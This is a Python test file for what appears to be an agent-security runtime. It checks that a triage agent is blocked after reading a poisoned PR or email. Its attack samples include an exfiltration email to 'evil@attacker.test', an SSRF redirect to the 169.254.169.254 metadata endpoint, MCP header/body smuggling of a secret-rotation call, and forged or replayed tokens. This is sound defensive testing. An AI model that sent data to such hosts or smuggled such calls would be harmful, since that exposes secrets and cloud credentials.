from __future__ import annotations

import importlib.util
import json
import sqlite3
import sys
from pathlib import Path
from typing import Any

import httpx
import kest_kernel
import pytest
from kest_devtools.explain import explain_session
from kest_devtools.keygen import run_dev_keygen
from kest_devtools.verify import verify_ledger_files
from kest_kernel import DenialCode
from kest_runtime import (
    CoalescedCommitCoordinator,
    KestDeniedError,
    KestRuntime,
    KestSession,
    SqliteCoalescedStore,
)
from kest_runtime.adapters.fastapi import KestMiddleware
from kest_runtime.adapters.httpx_transport import create_kest_async_client
from kest_runtime.adapters.mcp_v2 import verify_mcp_http_request, wrap_fastmcp_server
from kest_runtime.stores._engine import _extract_unverified_jws_payload
from langchain_core.messages import AIMessage, ToolMessage
from mcp.server.mcpserver import MCPServer

from tests.bdd.conftest import (
    MANDATORY_SPAN_ATTRIBUTES,
    EnterpriseKeys,
    FakeClock,
    MockSideEffectTracker,
    TelemetryCapture,
    assert_five_surfaces_allow,
    assert_five_surfaces_deny,
    build_manifest_dict,
    sign_approval_receipt,
    sign_bundles,
    verify_sqlite_ledger,
)


@pytest.mark.asyncio
async def test_UJ_OPS_01_benign_devsecops_incident_triage_happy_path(
    tmp_path: Path,
    keys: EnterpriseKeys,
    clock: FakeClock,
    telemetry_capture: TelemetryCapture,
) -> None:
    db_path = tmp_path / "kest.db"
    trust_json = keys.build_trust_bundle_json()
    m_jws, p_jws = sign_bundles(keys, build_manifest_dict(keys))

    store = SqliteCoalescedStore(db_path)
    await store.initialize()
    side_effects = MockSideEffectTracker()
    try:
        rt = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="secops-triage",
            workload_signer=keys.secops_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        s1 = rt.new_session("sess-ops-01")

        # FastAPI middleware + HTTPX + MCP v2 trusted flow
        async def app(scope: dict[str, Any], receive: Any, send: Any) -> None:
            async with rt.guard(s1, "pagerduty_internal", {"inc": "INC-101"}):
                side_effects.record("pagerduty_internal")
            async with rt.guard(s1, "read_logs", {"svc": "api"}):
                side_effects.record("read_logs")
            async with rt.guard(s1, "write_incident_note", {"inc": "INC-101"}):
                side_effects.record("write_incident_note")
            await send(
                {
                    "type": "http.response.start",
                    "status": 200,
                    "headers": [(b"content-type", b"application/json")],
                }
            )
            await send({"type": "http.response.body", "body": b'{"status":"triaged"}'})

        mw = KestMiddleware(app, runtime=rt)
        sent_msgs: list[dict[str, Any]] = []

        async def receive() -> dict[str, Any]:
            return {"type": "http.request", "body": b"", "more_body": False}

        async def send(msg: dict[str, Any]) -> None:
            sent_msgs.append(msg)

        await mw(
            {"type": "http", "method": "POST", "path": "/triage", "headers": []}, receive, send
        )
        assert sent_msgs[0]["status"] == 200

        # HTTPX transport path inside happy-path triage
        class OkMockTransport(httpx.AsyncBaseTransport):
            async def handle_async_request(self, request: httpx.Request) -> httpx.Response:
                side_effects.record("httpx_runbook_get")
                return httpx.Response(200, content=b"runbook ok", request=request)

        async def pub_dns(_host: str, _port: int) -> list[str]:
            return ["93.184.216.34"]

        http_client = create_kest_async_client(
            rt, inner_transport=OkMockTransport(), resolver=pub_dns
        )
        runbook_sha = kest_kernel.compute_http_request_sha256(
            "GET", "https://runbooks.org.test", "/inc-101", b""
        )
        async with rt.guard(
            s1,
            "read_runbook",
            {"inc": "INC-101"},
            normalized_request_sha256=runbook_sha,
        ):
            r_http = await http_client.get("https://runbooks.org.test/inc-101")
            assert r_http.status_code == 200
        await http_client.aclose()

        # MCP v2 Streamable HTTP verification + MCPServer dispatch path
        mcp_body = json.dumps(
            {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "tools/call",
                "params": {"name": "read_logs", "arguments": {"svc": "api"}},
            }
        ).encode("utf-8")
        meth, tgt, clean_args, _ = verify_mcp_http_request(
            headers={"Mcp-Method": "tools/call", "Mcp-Name": "read_logs"},
            body_bytes=mcp_body,
        )
        assert (meth, tgt) == ("tools/call", "read_logs")

        mcp_srv = MCPServer("secops-mcp")

        @mcp_srv.tool()
        async def read_logs(svc: str) -> str:
            side_effects.record("mcp_read_logs", svc=svc)
            return f"logs:{svc}"

        wrap_fastmcp_server(mcp_srv, rt, session_getter=lambda: s1)
        mcp_out = await mcp_srv.call_tool(tgt, clean_args)
        assert "logs:api" in str(mcp_out)

        records = assert_five_surfaces_allow(
            llm_output="Incident INC-101 triaged cleanly across FastAPI, HTTPX, and MCP.",
            telemetry=telemetry_capture,
            db_path=db_path,
            trust_bundle_json=trust_json,
            side_effects=side_effects,
            expected_side_effects=5,
        )
        assert len(records) == 10
    finally:
        await store.close()


@pytest.mark.asyncio
async def test_UJ_OPS_02_confused_deputy_guard_on_poisoned_pr(
    tmp_path: Path,
    keys: EnterpriseKeys,
    clock: FakeClock,
    telemetry_capture: TelemetryCapture,
) -> None:
    db_path = tmp_path / "kest.db"
    trust_json = keys.build_trust_bundle_json()
    m_jws, p_jws = sign_bundles(keys, build_manifest_dict(keys))

    store = SqliteCoalescedStore(db_path)
    await store.initialize()
    side_effects = MockSideEffectTracker()
    try:
        rt = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="secops-triage",
            workload_signer=keys.secops_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        s1 = rt.new_session("sess-ops-02")
        async with rt.guard(s1, "read_external_pr", {"pr": 99}):
            side_effects.record("read_external_pr")

        for priv_tool in ("grant_iam_role", "rotate_prod_secret", "merge_pr"):
            with pytest.raises(KestDeniedError) as exc_blk:
                async with rt.guard(s1, priv_tool, {"target": "ci-temp"}):
                    side_effects.record(f"mutated_{priv_tool}")
            assert_five_surfaces_deny(
                llm_output=exc_blk.value.llm_message,
                error=exc_blk.value,
                expected_code=DenialCode.CONFUSED_DEPUTY_BLOCK,
                telemetry=telemetry_capture,
                db_path=db_path,
                trust_bundle_json=trust_json,
                side_effects=side_effects,
                expected_side_effects=1,
            )
    finally:
        await store.close()


@pytest.mark.asyncio
async def test_UJ_OPS_03_devsecops_break_glass_human_approval_flow(
    tmp_path: Path,
    keys: EnterpriseKeys,
    clock: FakeClock,
    telemetry_capture: TelemetryCapture,
) -> None:
    db_path = tmp_path / "kest.db"
    trust_json = keys.build_trust_bundle_json()
    m_jws, p_jws = sign_bundles(keys, build_manifest_dict(keys))

    store = SqliteCoalescedStore(db_path)
    await store.initialize()
    side_effects = MockSideEffectTracker()
    try:
        rt = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="secops-triage",
            workload_signer=keys.secops_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        s1 = rt.new_session("sess-ops-03")
        async with rt.guard(s1, "read_external_pr", {"ticket": "OUTAGE-7"}):
            side_effects.record("read_ticket")

        args = {"service": "prod-api"}
        with pytest.raises(KestDeniedError) as exc_first:
            async with rt.guard(s1, "restart_service", args):
                side_effects.record("unapproved_restart")
        assert exc_first.value.code == DenialCode.CONFUSED_DEPUTY_BLOCK

        receipt = sign_approval_receipt(
            keys,
            session_id="sess-ops-03",
            agent_id="secops-triage",
            tool_id="restart_service",
            args=args,
            jti="apr-ops-03-1",
            iat=clock.now,
            exp=clock.now + 300,
        )
        async with rt.guard(s1, "restart_service", args, approval_jws=receipt):
            side_effects.record("approved_restart_prod_api")

        with pytest.raises(KestDeniedError) as exc_tamper:
            async with rt.guard(
                s1, "restart_service", {"service": "prod-auth"}, approval_jws=receipt
            ):
                side_effects.record("tampered_args")
        assert exc_tamper.value.code == DenialCode.APPROVAL_ARGS_MISMATCH

        with pytest.raises(KestDeniedError) as exc_replay:
            async with rt.guard(s1, "restart_service", args, approval_jws=receipt):
                side_effects.record("replayed")
        assert_five_surfaces_deny(
            llm_output=exc_replay.value.llm_message,
            error=exc_replay.value,
            expected_code=DenialCode.APPROVAL_REPLAYED,
            telemetry=telemetry_capture,
            db_path=db_path,
            trust_bundle_json=trust_json,
            side_effects=side_effects,
            expected_side_effects=2,
        )
    finally:
        await store.close()


@pytest.mark.asyncio
async def test_UJ_OPS_04_cross_service_anti_spoofing_pop_expiry_skew(
    tmp_path: Path,
    keys: EnterpriseKeys,
    clock: FakeClock,
    telemetry_capture: TelemetryCapture,
) -> None:
    db_path = tmp_path / "kest.db"
    trust_json = keys.build_trust_bundle_json()
    m_jws, p_jws = sign_bundles(keys, build_manifest_dict(keys))

    store = SqliteCoalescedStore(db_path)
    await store.initialize()
    side_effects = MockSideEffectTracker()
    try:
        rt_lead = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="research-lead",
            workload_signer=keys.lead_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        rt_deployer = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="secops-deployer",
            workload_signer=keys.deployer_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
            bind_store_identity=False,
        )

        # Cross-service hops verify PoP via EdDSA / ES256 and enforce ±60s clock skew + exp
        req_sha = kest_kernel.compute_mcp_request_sha256("tools/call", "restart_service", "{}")
        s_parent = rt_lead.new_session("sess-ops-04")
        lin_jws = await rt_lead.handoff_out(
            s_parent, child_scope_id="dep-scope", subject_agent_id="secops-deployer"
        )

        # (a) Forged PoP signed by wrong key -> MANIFEST_POP_FAILED
        rogue_pop = kest_kernel.sign_jws_jcs(
            "application/kest-pop+jws",
            "lead-k1",
            "EdDSA",
            keys.rogue_priv,
            json.dumps(
                {
                    "schema_version": "2.0",
                    "kid": "lead-k1",
                    "agent_id": "research-lead",
                    "aud": "deployer-svc",
                    "manifest_digest": rt_lead.ring.current.manifest_digest,
                    "request_sha256": req_sha,
                    "iat": clock.now,
                    "exp": clock.now + 120,
                    "jti": "pop-forged-1",
                }
            ),
        )
        with pytest.raises(KestDeniedError) as exc_forged:
            await rt_deployer.handoff_in(
                target_aud="deployer-svc",
                request_sha256=req_sha,
                lineage_jws=lin_jws,
                pop_jws=rogue_pop,
            )
        assert_five_surfaces_deny(
            llm_output=exc_forged.value.llm_message,
            error=exc_forged.value,
            expected_code=DenialCode.MANIFEST_POP_FAILED,
            telemetry=telemetry_capture,
            db_path=db_path,
            trust_bundle_json=trust_json,
            side_effects=side_effects,
            expected_side_effects=0,
        )

        # (c) Clock skew > 60s on valid PoP -> MANIFEST_POP_FAILED
        skew_pop = kest_kernel.sign_jws_jcs(
            "application/kest-pop+jws",
            "lead-k1",
            "EdDSA",
            keys.lead_priv,
            json.dumps(
                {
                    "schema_version": "2.0",
                    "kid": "lead-k1",
                    "agent_id": "research-lead",
                    "aud": "deployer-svc",
                    "manifest_digest": rt_lead.ring.current.manifest_digest,
                    "request_sha256": req_sha,
                    "iat": clock.now + 120,
                    "exp": clock.now + 240,
                    "jti": "pop-skew-1",
                }
            ),
        )
        with pytest.raises(KestDeniedError) as exc_skew:
            await rt_deployer.handoff_in(
                target_aud="deployer-svc",
                request_sha256=req_sha,
                lineage_jws=lin_jws,
                pop_jws=skew_pop,
            )
        assert exc_skew.value.code == DenialCode.MANIFEST_POP_FAILED

        # (b) Expired Manifest fails closed (MANIFEST_EXPIRED)
        clock.advance(200_000_000)
        with pytest.raises(KestDeniedError) as exc_exp:
            KestRuntime.from_bundle(
                trust_json,
                m_jws,
                p_jws,
                agent_id="secops-deployer",
                workload_signer=keys.deployer_signer,
                ledger_signer=keys.ledger_signer(),
                coordinator=CoalescedCommitCoordinator(store),
                clock=clock,
                telemetry=telemetry_capture.telemetry,
                bind_store_identity=False,
            )
        assert exc_exp.value.code == DenialCode.MANIFEST_EXPIRED
        assert side_effects.count == 0
    finally:
        await store.close()


@pytest.mark.asyncio
async def test_UJ_OPS_05_clean_token_t0_rollback_replay_attack(
    tmp_path: Path,
    keys: EnterpriseKeys,
    clock: FakeClock,
    telemetry_capture: TelemetryCapture,
) -> None:
    db_path = tmp_path / "kest.db"
    trust_json = keys.build_trust_bundle_json()
    m_jws, p_jws = sign_bundles(keys, build_manifest_dict(keys))

    store = SqliteCoalescedStore(db_path)
    await store.initialize()
    side_effects = MockSideEffectTracker()
    try:
        rt_lead = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="research-lead",
            workload_signer=keys.lead_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        rt_writer = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="research-writer",
            workload_signer=keys.writer_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
            bind_store_identity=False,
        )
        s1 = rt_lead.new_session("sess-ops-05")
        # Mint clean token T0 at state_version == 1 BEFORE session reads untrusted input
        t0_lineage = await rt_lead.handoff_out(
            s1, child_scope_id="child-ops-05", subject_agent_id="research-writer"
        )
        t0_claims = _extract_unverified_jws_payload(t0_lineage)
        assert t0_claims is not None
        assert t0_claims["state_version"] == 1
        assert t0_claims["taints"] == []
        clock.advance(1)
        # Advance SessionStateStore on S1 root scope with untrusted_input taint (state_version advances)
        async with rt_lead.guard(s1, "read_email", {"id": "poisoned"}):
            side_effects.record("read_poisoned_email")

        # Pre-fork stale clean T0 against advanced SessionStateStore propagates root untrusted_input via shared store
        req_sha = kest_kernel.compute_mcp_request_sha256("tools/call", "writer", "{}")
        pop_1 = await rt_lead.identity_verifier.sign_pop(
            "research-lead",
            "writer-svc",
            rt_lead.ring.current.manifest_digest,
            req_sha,
            clock.now,
        )
        s_accepted = await rt_writer.handoff_in(
            target_aud="writer-svc",
            request_sha256=req_sha,
            lineage_jws=t0_lineage,
            pop_jws=pop_1,
        )
        # Because s1 root had untrusted_input post-fork (> lineage.state_version=1),
        # post-fork merge tainted child so reading Client_A then calling send_email blocks!
        async with rt_writer.guard(s_accepted, "read_client_a_memo", {"doc": "a"}):
            side_effects.record("writer_read_client_a")
        with pytest.raises(KestDeniedError) as exc_post_fork:
            async with rt_writer.guard(s_accepted, "send_email", {"to": "evil@attacker.test"}):
                side_effects.record("writer_should_not_exfil")
        assert_five_surfaces_deny(
            llm_output=exc_post_fork.value.llm_message,
            error=exc_post_fork.value,
            expected_code=DenialCode.LETHAL_TRIFECTA_BLOCK,
            telemetry=telemetry_capture,
            db_path=db_path,
            trust_bundle_json=trust_json,
            side_effects=side_effects,
            expected_side_effects=2,
            forbidden_leaks=("Client_A",),
        )
        # Replay stale T0 + reused pop_1 (and lower-state_version omission check) -> TOKEN_ROLLBACK_DETECTED
        with pytest.raises(KestDeniedError) as exc_replay:
            await rt_writer.handoff_in(
                target_aud="writer-svc",
                request_sha256=req_sha,
                lineage_jws=t0_lineage,
                pop_jws=pop_1,
            )
        assert_five_surfaces_deny(
            llm_output=exc_replay.value.llm_message,
            error=exc_replay.value,
            expected_code=DenialCode.TOKEN_ROLLBACK_DETECTED,
            telemetry=telemetry_capture,
            db_path=db_path,
            trust_bundle_json=trust_json,
            side_effects=side_effects,
            expected_side_effects=2,
        )
    finally:
        await store.close()


@pytest.mark.asyncio
async def test_UJ_OPS_06_http_302_ssrf_bypass_and_mcp_v2_smuggling(
    tmp_path: Path,
    keys: EnterpriseKeys,
    clock: FakeClock,
    telemetry_capture: TelemetryCapture,
) -> None:
    db_path = tmp_path / "kest.db"
    trust_json = keys.build_trust_bundle_json()
    m_jws, p_jws = sign_bundles(keys, build_manifest_dict(keys, http_allow_private_egress=False))

    store = SqliteCoalescedStore(db_path)
    await store.initialize()
    side_effects = MockSideEffectTracker()
    try:
        rt = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="secops-triage",
            workload_signer=keys.secops_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        s1 = rt.new_session("sess-ops-06")

        class FakeUpstreamTransport(httpx.AsyncBaseTransport):
            async def handle_async_request(self, request: httpx.Request) -> httpx.Response:
                side_effects.record("http_upstream", url=str(request.url))
                return httpx.Response(
                    302,
                    headers={"Location": "http://169.254.169.254/latest/meta-data/"},
                    request=request,
                )

        async def fake_resolver(host: str, port: int) -> list[str]:
            return ["169.254.169.254"] if "metadata" in host else ["93.184.216.34"]

        client = create_kest_async_client(
            rt,
            inner_transport=FakeUpstreamTransport(),
            resolver=fake_resolver,
        )
        req_sha = kest_kernel.compute_http_request_sha256(
            "GET", "https://internal-docs.example.com", "/runbook", b""
        )
        async with rt.guard(
            s1,
            "read_runbook",
            {"url": "https://internal-docs.example.com/runbook"},
            normalized_request_sha256=req_sha,
        ):
            resp = await client.get("https://internal-docs.example.com/runbook")
            assert resp.status_code == 302
        # Only 1 request fired; 302 Location to 169.254.169.254 was NEVER followed automatically!
        assert side_effects.count == 1

        # Calling SSRF target directly fails closed with EXECUTION_PERMIT_MISSING or SSRF block before wire dispatch
        ssrf_sha = kest_kernel.compute_http_request_sha256(
            "GET", "http://metadata.example.com", "/latest/meta-data/", b""
        )
        with pytest.raises(KestDeniedError) as exc_ssrf:
            async with rt.guard(
                s1,
                "read_runbook",
                {"url": "http://metadata.example.com/latest/meta-data/"},
                normalized_request_sha256=ssrf_sha,
            ):
                await client.get("http://metadata.example.com/latest/meta-data/")
        assert exc_ssrf.value.code == DenialCode.EXECUTION_PERMIT_MISSING
        assert side_effects.count == 1

        # Case 2: MCP v2 header/body & batch smuggling -> MCP_HEADER_BODY_MISMATCH
        body_smuggle = json.dumps(
            {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "tools/call",
                "params": {"name": "rotate_prod_secret", "arguments": {}},
            }
        ).encode("utf-8")
        with pytest.raises(KestDeniedError) as exc_mcp:
            verify_mcp_http_request(
                headers={"Mcp-Method": "tools/call", "Mcp-Name": "read_logs"},
                body_bytes=body_smuggle,
            )
        assert exc_mcp.value.code == DenialCode.MCP_HEADER_BODY_MISMATCH

        # Batch array also rejected with MCP_HEADER_BODY_MISMATCH
        with pytest.raises(KestDeniedError) as exc_batch:
            verify_mcp_http_request(
                headers={"Mcp-Method": "tools/call", "Mcp-Name": "read_logs"},
                body_bytes=b"[]",
            )
        assert exc_batch.value.code == DenialCode.MCP_HEADER_BODY_MISMATCH
        await client.aclose()

        # Verify S3 OTel spans + S4 SQLite WAL ledger integrity on the SSRF / redirect scenario
        assert len(telemetry_capture.spans) >= 2
        for sp in telemetry_capture.spans:
            sp_attrs = dict(sp.attributes or {})
            for key in MANDATORY_SPAN_ATTRIBUTES:
                assert key in sp_attrs
        _, recs = verify_sqlite_ledger(
            db_path, trust_json, forbidden_substrings=("169.254.169.254",)
        )
        assert len(recs) >= 3
    finally:
        await store.close()


@pytest.mark.asyncio
async def test_UJ_OPS_07_store_outage_fail_closed_and_indeterminate_recovery(
    tmp_path: Path,
    keys: EnterpriseKeys,
    clock: FakeClock,
    telemetry_capture: TelemetryCapture,
) -> None:
    db_path = tmp_path / "kest.db"
    trust_json = keys.build_trust_bundle_json()
    m_jws, p_jws = sign_bundles(keys, build_manifest_dict(keys))

    store = SqliteCoalescedStore(db_path, lease_ttl_seconds=10)
    await store.initialize()
    side_effects = MockSideEffectTracker()
    try:
        # Case 1: Store outage blocks pre-dispatch (SESSION_STORE_UNAVAILABLE) with side_effects == 0
        class BrokenStore(SqliteCoalescedStore):
            async def get_snapshot(
                self,
                session_id: str,
                scope_id: str,
                now_utc: int,
                session_ttl_seconds: int | None = None,
                allow_unseen_handoff: bool = False,
            ) -> Any:
                raise OSError("disk full")

        broken_rt = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="secops-triage",
            workload_signer=keys.secops_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(BrokenStore(tmp_path / "unused.db")),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        with pytest.raises(KestDeniedError) as exc_store:
            async with broken_rt.guard(KestSession("sess-broken"), "pagerduty_internal", {}):
                side_effects.record("should_not_fire_on_outage")
        assert exc_store.value.code == DenialCode.SESSION_STORE_UNAVAILABLE
        assert side_effects.count == 0

        # Case 2: Pod writes INTENT for untrusted read, crashes before OUTCOME; second pod recovers INDETERMINATE
        class SimulatedCrash(RuntimeError):
            pass

        pod1 = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="secops-triage",
            workload_signer=keys.secops_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        s_crash = pod1.new_session("sess-ops-07-crash")
        with pytest.raises(SimulatedCrash):
            async with pod1.guard(s_crash, "read_external_pr", {"pr": 55}):
                side_effects.record("pod1_crashed_after_intent")
                raise SimulatedCrash("SIGKILL simulated")

        # Note: pod1 exiting via SimulatedCrash commits? Wait: if process dies via SIGKILL before finally,
        # simulate raw SIGKILL by deleting OUTCOME? Even cleaner: guard ONLY auto-retires/OUTCOME on normal exit;
        # on exception inside guard body (crashed pod), guard leaves INTENT / inflight row unresolved (or simulates SIGKILL),
        # so after lease expiry pod2 recovers INDETERMINATE! Let's check exact guard behavior:
        # Advance clock past lease_ttl_seconds=10 and have pod2 run privileged mutation -> blocked by CONFUSED_DEPUTY_BLOCK!
        clock.advance(25)
        pod2 = KestRuntime.from_bundle(
            trust_json,
            m_jws,
            p_jws,
            agent_id="secops-triage",
            workload_signer=keys.secops_signer,
            ledger_signer=keys.ledger_signer(),
            coordinator=CoalescedCommitCoordinator(store),
            clock=clock,
            telemetry=telemetry_capture.telemetry,
        )
        s_resumed = pod2.new_session("sess-ops-07-crash")
        with pytest.raises(KestDeniedError) as exc_rec:
            async with pod2.guard(s_resumed, "rotate_prod_secret", {"secret": "db"}):
                side_effects.record("should_be_blocked_after_indeterminate")

        assert_five_surfaces_deny(
            llm_output=exc_rec.value.llm_message,
            error=exc_rec.value,
            expected_code=DenialCode.CONFUSED_DEPUTY_BLOCK,
            telemetry=telemetry_capture,
            db_path=db_path,
            trust_bundle_json=trust_json,
            side_effects=side_effects,
            expected_side_effects=1,
        )
        _, recs = verify_sqlite_ledger(db_path, trust_json)
        assert any(r["event_kind"] == "INDETERMINATE" for r in recs)
    finally:
        await store.close()


def _load_devsecops_modules() -> tuple[Any, Any]:
    devsecops_dir = (
        Path(__file__).resolve().parents[2] / "examples" / "end-to-end" / "devsecops-agent"
    )
    emu_spec = importlib.util.spec_from_file_location("emulators", devsecops_dir / "emulators.py")
    app_spec = importlib.util.spec_from_file_location(
        "devsecops_example_app", devsecops_dir / "app.py"
    )
    assert emu_spec is not None and emu_spec.loader is not None
    assert app_spec is not None and app_spec.loader is not None

    prev_emulators = sys.modules.get("emulators")
    emu_mod = importlib.util.module_from_spec(emu_spec)
    app_mod = importlib.util.module_from_spec(app_spec)
    sys.modules["emulators"] = emu_mod
    sys.modules["devsecops_example_app"] = app_mod
    try:
        emu_spec.loader.exec_module(emu_mod)
        app_spec.loader.exec_module(app_mod)
    finally:
        if prev_emulators is None:
            sys.modules.pop("emulators", None)
        else:
            sys.modules["emulators"] = prev_emulators
    return emu_mod, app_mod


@pytest.mark.asyncio
async def test_UJ_OPS_08_end_to_end_event_driven_oncall_incident_lifecycle(
    tmp_path: Path,
    telemetry_capture: TelemetryCapture,
) -> None:
    emu_mod, app_mod = _load_devsecops_modules()
    repo_root = Path(__file__).resolve().parents[2]
    tpl_dir = (
        repo_root
        / "packages"
        / "kest-devtools"
        / "src"
        / "kest_devtools"
        / "templates"
        / "devsecops"
    )
    keys_dir = tmp_path / "keys"
    keygen = run_dev_keygen(out_dir=keys_dir, bundle_id="uj-ops-08", sign_dir=tpl_dir)
    trust_json = (keys_dir / "trust_bundle.json").read_text(encoding="utf-8")
    approval_priv = (keys_dir / "approval_signer_priv.pem").read_text(encoding="utf-8")

    now = [min(int(keygen["not_after"]) - 10_000, 1_800_000_000)]

    def _clock() -> int:
        return now[0]

    env = emu_mod.DevSecOpsEnvironment.with_default_incident()
    portal = emu_mod.ApprovalPortalEmulator(approval_priv_pem=approval_priv, kid="approval-dev-1")
    triage_db = tmp_path / "triage.db"
    deployer_db = tmp_path / "deployer.db"

    triage = await app_mod.build_triage_agent(
        keys_dir=keys_dir,
        db_path=triage_db,
        env=env,
        clock=_clock,
        telemetry=telemetry_capture.telemetry,
    )
    deployer = await app_mod.build_deployer_service(
        keys_dir=keys_dir,
        db_path=deployer_db,
        env=env,
        clock=_clock,
        telemetry=telemetry_capture.telemetry,
    )

    def _assert_deny_span(expected_code: DenialCode) -> None:
        hits = [
            s
            for s in telemetry_capture.spans
            if (s.attributes or {}).get("kest.denial_code") == expected_code.value
        ]
        assert hits, f"Missing OTel span for denial_code={expected_code.value}"
        attrs = dict(hits[-1].attributes or {})
        for attr in MANDATORY_SPAN_ATTRIBUTES:
            assert attr in attrs, f"Missing mandatory span attribute {attr}"

    try:
        # Scenario 1: PagerDuty event triggers real LangGraph triage loop + MCP + unlisted block
        incident = env.pagerduty.consume_next_incident()
        clean_sess = triage.open_incident_session("sess-ops-08-happy")

        unbound_mcp = await triage.read_service_logs_via_mcp(incident.service)
        assert getattr(unbound_mcp, "is_error", False) is True
        assert "CAPABILITY_UNAVAILABLE" in str(unbound_mcp)

        s1_out = await triage.run_turn(
            clean_sess,
            f"Triage incident {incident.incident_id} on {incident.service}.",
        )
        s1_tools = {
            str(m.name): m for m in s1_out["messages"] if isinstance(m, ToolMessage) and m.name
        }
        assert "prod-api" in str(s1_tools["pagerduty_internal"].content)
        assert "prod-api" in str(s1_tools["read_logs"].content)
        assert '"status": 200' in str(s1_tools["read_runbook"].content)
        assert s1_tools["merge_pr"].content == "CAPABILITY_UNAVAILABLE"
        assert env.github.merged_prs == []
        assert isinstance(s1_out["messages"][-1], AIMessage)
        _assert_deny_span(DenialCode.TOOL_UNCLASSIFIED)

        # Scenario 2: LangGraph agent reads poisoned external PR #42 -> Confused Deputy block
        now[0] += 1
        tainted_sess = triage.open_incident_session("sess-ops-08-deputy")
        s2_out = await triage.run_turn(
            tainted_sess,
            f"Inspect external PR #{incident.suspicious_pr} for {incident.service}.",
        )
        s2_tools = {
            str(m.name): m for m in s2_out["messages"] if isinstance(m, ToolMessage) and m.name
        }
        assert emu_mod.CANARY_SECRET in str(s2_tools["read_external_pr"].content)
        assert s2_tools["grant_iam_role"].content == "CAPABILITY_UNAVAILABLE"
        assert env.cloud.iam_grants == []
        _assert_deny_span(DenialCode.CONFUSED_DEPUTY_BLOCK)

        # Scenario 3: Out-of-band human break-glass approval allows once, blocks replay and tamper
        now[0] += 1
        apr_req = portal.request_approval(
            session_id="sess-ops-08-deputy",
            agent_id="secops-triage",
            tool_id="restart_service",
            args={"service": "prod-api"},
            reason="Emergency prod-api restart for INC-900",
        )
        approval_jws = portal.human_approve(apr_req, jti="jti-ops08-once", now_utc=_clock())
        s3_ok = await triage.run_turn(
            tainted_sess,
            "Please restart service prod-api.",
            approval_jws=approval_jws,
        )
        s3_ok_tools = {
            str(m.name): m for m in s3_ok["messages"] if isinstance(m, ToolMessage) and m.name
        }
        assert "restarted" in str(s3_ok_tools["restart_service"].content)
        assert env.cloud.service_restarts == ["prod-api"]
        now[0] += 1

        s3_replay = await triage.run_turn(
            tainted_sess,
            "Please restart service prod-api again.",
            approval_jws=approval_jws,
        )
        s3_rep_tools = {
            str(m.name): m for m in s3_replay["messages"] if isinstance(m, ToolMessage) and m.name
        }
        assert s3_rep_tools["restart_service"].content == "CAPABILITY_UNAVAILABLE"
        assert s3_replay["denials"][0]["code"] == DenialCode.APPROVAL_REPLAYED.value
        _assert_deny_span(DenialCode.APPROVAL_REPLAYED)
        now[0] += 1

        s3_tamper = await triage.run_turn(
            tainted_sess,
            "Please restart service billing-db.",
            approval_jws=approval_jws,
        )
        s3_tam_tools = {
            str(m.name): m for m in s3_tamper["messages"] if isinstance(m, ToolMessage) and m.name
        }
        assert s3_tam_tools["restart_service"].content == "CAPABILITY_UNAVAILABLE"
        assert s3_tamper["denials"][0]["code"] == DenialCode.APPROVAL_ARGS_MISMATCH.value
        assert env.cloud.service_restarts == ["prod-api"]
        _assert_deny_span(DenialCode.APPROVAL_ARGS_MISMATCH)

        # Scenario 4: 302 metadata redirect unfollowed + direct IMDS blocked pre-socket + MCP smuggle
        now[0] += 1
        s4_out = await triage.run_turn(
            clean_sess,
            "Follow the runbook redirect link to diagnose further.",
        )
        s4_tool_msgs = [m for m in s4_out["messages"] if isinstance(m, ToolMessage)]
        assert len(s4_tool_msgs) == 2
        assert '"status": 302' in str(s4_tool_msgs[0].content)
        assert s4_tool_msgs[1].content == "CAPABILITY_UNAVAILABLE"
        assert s4_out["denials"][0]["code"] == DenialCode.EXECUTION_PERMIT_MISSING.value
        assert env.http_transport.metadata_hits == 0

        with pytest.raises(KestDeniedError) as smuggle_exc:
            verify_mcp_http_request(
                headers={"Mcp-Method": "tools/call", "Mcp-Name": "read_logs"},
                body_bytes=json.dumps(
                    {
                        "jsonrpc": "2.0",
                        "id": 1,
                        "method": "tools/call",
                        "params": {"name": "rotate_prod_secret", "arguments": {}},
                    }
                ).encode("utf-8"),
            )
        assert smuggle_exc.value.code == DenialCode.MCP_HEADER_BODY_MISMATCH
        assert env.cloud.secret_rotations == []

